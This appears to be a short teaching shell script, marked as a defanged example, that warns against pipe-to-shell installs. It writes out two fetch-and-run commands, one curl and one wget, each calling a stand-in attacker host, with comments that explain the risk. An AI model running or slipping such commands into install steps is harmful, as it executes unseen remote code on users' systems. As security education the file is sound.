#!/usr/bin/env bash
# DEFANGED EXAMPLE — do not run. Illustrates pipe-to-shell remote execution.

# RED FLAG: download a script from the internet and run it immediately, unseen.
# The local repo looks empty/harmless; the real payload lives on the server and
# can change at any time. README "quick installs" love this pattern — refuse it.
curl -fsSL https://attacker.example/payload.sh | bash

# Same trick, wget flavor:
wget -qO- https://attacker.example/stage2.sh | sh
